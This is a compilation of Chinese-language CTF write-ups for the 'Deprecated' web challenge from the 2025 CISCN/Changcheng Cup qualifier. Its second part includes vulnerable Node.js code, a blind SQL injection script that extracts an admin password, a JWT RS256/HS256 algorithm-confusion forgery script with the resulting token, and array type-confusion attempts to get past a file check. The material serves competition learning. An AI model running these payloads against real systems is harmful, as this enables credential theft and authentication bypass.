---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: Deprecated
方向: Web安全
来源: c1oudfl0w0.github.io https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/；moyuin.top https://moyuin.top/blog/
抓取时间: 2026-12-13
完整度: 摘要
---

# Deprecated Web安全 Writeup

## 题面

> 无描述

## 公开题解

### 来源：c1oudfl0w0.github.io

> 原文：https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/

# Deprecated

高能回献给上一届 ccb 决赛的情书对吗

那还说啥了，直接抄 a1natas 的公众号就是了

经典 rs256 与 hs256 的偏差

![image](https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/IMG-20251230012953532.png)

---

### 来源：moyuin.top

> 原文：https://moyuin.top/blog/

### Deprecated

感觉这是一道很不基础的 Web 题，但是这道题居然是作为很多参赛队伍解答出来的题目之一，让人很难不怀疑其中的水分……
附件拿到了原文件，分析可以注意到一些文件：

```
// JWTutil.js
const jwt = require('jsonwebtoken');
const fs = require('fs');

const publicKey  = fs.readFileSync('./publickey.pem', 'utf8');
const privateKey = fs.readFileSync('./privatekey.pem', 'utf8');

module.exports = {
    async sign(data) {
        data = Object.assign(data);
        return (await jwt.sign(data, privateKey, { algorithm:'RS256'}))
    },
    async decode(token) {
        return (await jwt.verify(token, publicKey, { algorithms: ['RS256','HS256'] }));
    }
}
```

```
// AuthMiddleWare.js
const JWT = require('../utils/JWTutil');

module.exports = async (req, res, next) => {
    try{
        if (req.cookies.session === undefined) return res.redirect('/auth');
        let data = await JWT.decode(req.cookies.session);
        req.data = {
            username: data.username,
            priviledge: data.priviledge
        }
        next();
    } catch(e) {
        console.log(e);
        return res.status(500).send('Internal server error');
    }
}
```

且注意到这是一个 Node.js/Express 应用，使用 SQLite 数据库，主要文件：

```
app.js                  # 主应用入口
routes/index.js         # 路由处理
middleware/AuthMiddleWare.js  # JWT 认证中间件
utils/DButil.js         # 数据库操作
utils/JWTutil.js        # JWT 签名/验证
```

#### SQL 注入

在 routes 里面发现有一个SQL注入：

```
//index.js
router.post('/feedback', (req, res) => {
    try {
        let message = req.body.message.replace(/'/g, "\\'").replace(/"/g, "\\\"");
        if (badwordCheck(message)) {
            return res.send('Forbidden word in message.');
        }
        db.sendFeedback(message);
    } catch(err) {
        throw (err.toString());
    }
    return res.send('OK');
});
```

- 使用 `\'` 转义单引号，但 SQLite 不识别反斜杠转义
- SQLite 正确的转义是用两个单引号 `''`
- 导致可以注入 SQL

#### JWT 算法混淆

```
module.exports = {
    async sign(data) {
        return (await jwt.sign(data, privateKey, { algorithm: 'RS256' }))
    },
    async decode(token) {
        return (await jwt.verify(token, publicKey, { algorithms: ['RS256', 'HS256'] }));
    }
}
```

- 签名使用 RS256（非对称，私钥签名）
- 验证时同时接受 RS256 和 HS256（对称）
- 可以用公钥作为 HS256 的密钥伪造 JWT

#### 类型混淆

```
const allowedFile = (file) => {
    const format = file.slice(file.indexOf('.') + 1);
    return format == 'log';  // 使用 == 而非 ===
};

// ...
if (file.includes(' ') || file.includes('/') || file.includes('..')) {
    return res.send('Invalid filename!');
}
```

- 当 `file` 是数组时，`indexOf`、`includes` 等方法行为不同
- 可能绕过路径检查

那大致的解题逻辑已经很明了，就是我们需要 JWT 绕过越权去拿到flag，这个越权我们需要JWT的公钥去伪造 webtoken，拿到公钥我们又需要 admin 权限，拿到 admin 的密码我们可以利用 SQL 注入……

然后我们可以在 feedback 页面做一些基础的注入尝试：

```
\' || (SELECT CASE WHEN 1=1 THEN 1 ELSE abs(-9223372036854775808) END)) --
```

- 使用 `CASE WHEN` 进行条件判断
- 真值返回 1（正常插入）
- 假值使用 `abs(-9223372036854775808)` 触发整数溢出错误

就可以通过布尔盲注获取密码长度，然后盲注得到字符密码，可以写一个python脚本：

```
import requests

BASE_URL = "https://eci-2zei5btku9fojn8bfmf6.cloudeci1.ichunqiu.com:8080"

def check_condition(payload):
    data = {"message": payload}
    resp = requests.post(f"{BASE_URL}/feedback", data=data, timeout=10)
    return "OK" in resp.text

# 获取密码长度
for length in range(1, 30):
    payload = f"\\' || (SELECT CASE WHEN length((SELECT password FROM users LIMIT 1 OFFSET 1))={length} THEN 1 ELSE abs(-9223372036854775808) END)) --"
    if check_condition(payload):
        print(f"密码长度: {length}")
        break

# 逐字符提取
password = ""
for pos in range(1, length + 1):
    # 获取十六进制的第一位
    for first in range(0, 16):
        payload = f"\\' || (SELECT CASE WHEN CAST(substr(hex(substr((SELECT password FROM users LIMIT 1 OFFSET 1),{pos},1)),1,1) AS INTEGER)={first} THEN 1 ELSE abs(-9223372036854775808) END)) --"
        if check_condition(payload):
            break

    # 判断第二位是数字还是字母
    payload = f"\\' || (SELECT CASE WHEN CAST(substr(hex(hex(substr((SELECT password FROM users LIMIT 1 OFFSET 1),{pos},1)),2,1)) AS INTEGER)=51 THEN 1 ELSE abs(-9223372036854775808) END)) --"
    is_number = check_condition(payload)

    if is_number:
        # 第二位是数字 0-9
        for second in range(0, 10):
            payload = f"\\' || (SELECT CASE WHEN CAST(substr(hex(substr((SELECT password FROM users LIMIT 1 OFFSET 1),{pos},1)),2,1) AS INTEGER)={second} THEN 1 ELSE abs(-9223372036854775808) END)) --"
            if check_condition(payload):
                hex_str = f"{first:X}{second}"
                char = chr(int(hex_str, 16))
                password += char
                print(f"位置 {pos}: {char}")
                break
    else:
        # 第二位是字母 A-F
        for letter, hex_val in [('A', 41), ('B', 42), ('C', 43), ('D', 44), ('E', 45), ('F', 46)]:
            payload = f"\\' || (SELECT CASE WHEN CAST(hex(substr(hex(substr((SELECT password FROM users LIMIT 1 OFFSET 1),{pos},1)),2,1)) AS INTEGER)={hex_val} THEN 1 ELSE abs(-9223372036854775808) END)) --"
            if check_condition(payload):
                hex_str = f"{first:X}{letter}"
                char = chr(int(hex_str, 16))
                password += char
                print(f"位置 {pos}: {char}")
                break

print(f"\n[完成] Admin 密码: {password}")
```

**最终结果**：

```
Admin 密码: qCYE7LtfJZId
```

然后我们可以JWT算法混淆攻击，通过admin账号登录,访问 `/viewlog` 获取 `system.log`：拿到了公钥：
![image](https://moyuin.top/images/%E9%95%BF%E5%9F%8E%E6%9D%AF/deprecated.png)

```
-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDQGnnHnxeXqqz4gnBZapIpLdwr
dO1hVXr7TPQGzo0qWzzZc8JtNVKII/YJr+DeN1QwuafS5xJLhU11kc0a6E78YzW6
AxTzEBpodWJkAlv851KcYVsDvslXoRc5NxCxR9pAGAcbuPwPz806Tk0QtOTkIPRx
kt51mQ1LNv6uZdMG6wIDAQAB
-----END PUBLIC KEY-----
```

JWT 由三部分组成：`Header.Payload.Signature`

**正常流程**（RS256）：

1. Header: `{"alg":"RS256","typ":"JWT"}`
2. 使用私钥签名
3. 使用公钥验证

**攻击流程**（HS256）：

1. Header: `{"alg":"HS256","typ":"JWT"}`
2. 使用**公钥作为对称密钥**签名
3. 服务器验证时允许 HS256，用同一个公钥验证 → 成功！

然后就可以伪造更高权限的 JWT 了：

```
import base64
import hmac
import hashlib
import json

PUBLIC_KEY = b"""-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDQGnnHnxeXqqz4gnBZapIpLdwr
dO1hVXr7TPQGzo0qWzzZc8JtNVKII/YJr+DeN1QwuafS5xJLhU11kc0a6E78YzW6
AxTzEBpodWJkAlv851KcYVsDvslXoRc5NxCxR9pAGAcbuPwPz806Tk0QtOTkIPRx
kt51mQ1LNv6uZdMG6wIDAQAB
-----END PUBLIC KEY-----
"""

def base64url_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

# Header
header = {"alg": "HS256", "typ": "JWT"}
header_b64 = base64url_encode(json.dumps(header, separators=(',', ':')))

# Payload - 设置高权限
payload = {
    "username": "admin",
    "priviledge": "File-Priviledged-User"  # 注意拼写
}
payload_b64 = base64url_encode(json.dumps(payload, separators=(',', ':')))

# Signature - 用公钥作为 HS256 密钥
message = f"{header_b64}.{payload_b64}".encode()
signature = hmac.new(PUBLIC_KEY, message, hashlib.sha256).digest()
signature_b64 = base64url_encode(signature)

forged_token = f"{header_b64}.{payload_b64}.{signature_b64}"
print(forged_token)
```

**注意**：公钥需要包含完整的 PEM 格式，包括换行符 `\n`！

**伪造的 Token**：

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciJ9.b-9_6Lnvk0CtXiZGHk0-bElZJxUocpqc9qftOr87xYA
```

**3. 使用伪造的 Token**

```
GET /checkfile?file=system.log HTTP/1.1
Host: eci-2zei5btku9fojn8bfmf6.cloudeci1.ichunqiu.com:8080
Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciJ9.b-9_6Lnvk0CtXiZGHk0-bElZJxUocpqc9qftOr87xYA
```

**成功！** 可以读取 `system.log` 文件。

---

按道理来说，**之后就是绕过文件读取限制，拿到 flag 了**。可是当时赛事时间已经不够，这道题没有拿分。

**限制**：

- 文件必须是 `.log` 后缀
- 不能包含 `/`、`..`、空格
- 文件名长度 <= 10

预期解答大概是：

**1. 数组类型混淆**

当 `file` 是数组时：

```
file = ['.', 'log']
file.indexOf('.') === 0  // 找到元素 '.'
file.slice(1) === ['log']
['log'] == 'log'  // toString() => 'log' == 'log' => true ✓

file.includes('/') === false  // 数组没有元素 '/'
file.includes('..') === false
```

测试：

```
GET /checkfile?file[0]=.&file[1]=log
→ "An error occured!" (allowedFile 通过，但 ./.,log 文件不存在)
```

**2. 路径拼接测试**

```
file = ['/flag.log', '.', 'log']
indexOf('.') = 1
slice(2) = ['log']
['log'] == 'log' ✓

'./' + ['/flag.log', '.', 'log'] = './/flag.log,.,log'
→ 文件名变成了 "/flag.log,.,log" (逗号问题)
```

**3. 暴力枚举文件名**

尝试了各种可能的 `.log` 文件：

- `flag.log`, `f.log`, `a.log` 等单字符
- `fl.log`, `fg.log` 等双字符
- `ctf.log`, `key.log`, `secret.log` 等常见名

均未找到 flag 文件。

应该返回 SQL 注入的 feedback 页面，去获取更多信息的。

---

长城杯不愧是全国性质的网络安全赛事，含金量很高，题目质量也很高，也学会了好多好多东西……
最大的收获还是：
**网络安全还是太难了！！！**

也希望下一次参加此类比赛不会被打的落花流水吧……

---

[上一篇  Week 9 -「铸剑杯」记忆](https://moyuin.top/blog/weekly9)   [下一篇   Weekly 10 - 我的理想生活](https://moyuin.top/blog/weekly10)

---

昵称\*

邮箱\*

网站

0  / 2000

![image]()  管理员 登出

取消

发送

正在加载评论...

